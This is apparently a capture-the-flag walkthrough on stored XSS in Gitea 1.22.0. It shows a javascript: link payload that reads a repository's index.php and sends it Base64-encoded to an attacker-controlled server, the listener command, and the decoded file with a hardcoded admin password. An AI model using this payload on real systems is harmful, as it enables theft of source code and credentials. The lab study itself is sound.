---
description: >-
  XSS Source Code Theft notes for web application penetration testing, exploitation workflow, payload validation, impact review, and remediation context.
icon: shield-halved
hidden: false
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# XSS Source Code Theft

### XSS on Gitea (v1.22.0)

Sur `http://localhost:3000` ➜ **Gitea** accessible.

<figure><img src="../../.gitbook/assets/{1879616B-7399-4046-AD97-B5758EB0CB84}.png" alt=""><figcaption></figcaption></figure>

Connection with the credentials for Axel.

<figure><img src="../../.gitbook/assets/image (2942).png" alt=""><figcaption></figcaption></figure>

Vulnerability XSS knowne.

<figure><img src="../../.gitbook/assets/image (2944).png" alt=""><figcaption></figcaption></figure>

We create a project with a description containing:

```bash
<a href=javascript:alert()>XSS test</a>

```

<figure><img src="../../.gitbook/assets/image (2947).png" alt=""><figcaption></figcaption></figure>

* Result:

<figure><img src="../../.gitbook/assets/image (2946).png" alt=""><figcaption></figcaption></figure>

### Mail Intercepted via LinPEAS

<figure><img src="../../.gitbook/assets/image (2948).png" alt=""><figcaption></figcaption></figure>

content of an email:
* jobert@localhost must verify the repository Gitea

<figure><img src="../../.gitbook/assets/image (2949).png" alt=""><figcaption></figcaption></figure>

We send a link XSS containing a script exfiltration that reads the content of the page `index.php` of the repository Gitea, encodes it en Base64, then sends it to our web server

{% code overflow="wrap" %}
```bash
<a href="javascript:fetch('http://localhost:3000/administrator/Employee-management/raw/branch/main/index.php').then(response => response.text()).then(data => fetch('http://10.10.14.192:8080/?d=' + encodeURIComponent(btoa(unescape(encodeURIComponent(data))))));">PWNED</a>

```

{% endcode %}

<figure><img src="../../.gitbook/assets/image (2952).png" alt=""><figcaption></figcaption></figure>

#### Via our web server

```bash
python -m http.server 8080

```

<figure><img src="../../.gitbook/assets/image (2953).png" alt=""><figcaption></figcaption></figure>

#### Exfiltrated Content (Base64 Decoded):

```bash
echo "PD9waHAKJHZhbGlkX3VzZXJuYW1lID0gJ2FkbWluJzsKJHZhbGlkX3Bhc3N3b3JkID0gJ0lLdzc1ZVIwTVI3Q01JeGhIMCc7CgppZiAoIWlzc2V0KCRfU0VSVkVSWydQSFBfQVVUSF9VU0VSJ10pIHx8ICFpc3NldCgkX1NFUlZFUlsnUEhQX0FVVEhfUFcnXSkgfHwgCiAgICAkX1NFUlZFUlsnUEhQX0FVVEhfVVNFUiddICE9ICR2YWxpZF91c2VybmFtZSB8fCAkX1NFUlZFUlsnUEhQX0FVVEhfUFcnXSAhPSAkdmFsaWRfcGFzc3dvcmQpIHsKICAgIAogICAgaGVhZGVyKCdXV1ctQXV0aGVudGljYXRlOiBCYXNpYyByZWFsbT0iRW1wbG95ZWUgTWFuYWdlbWVudCInKTsKICAgIGhlYWRlcignSFRUUC8xLjAgNDAxIFVuYXV0aG9yaXplZCcpOwogICAgZXhpdDsKfQoKaGVhZGVyKCdMb2NhdGlvbjogZGFzaGJvYXJkLnBocCcpOwpleGl0Owo%2FPgoK" | base64 -d

```
* $valid/_username = 'admin';
* $valid/_password = 'IKw75eR0MR7CMIxhH0';

<figure><img src="../../.gitbook/assets/image (2954).png" alt=""><figcaption></figcaption></figure>
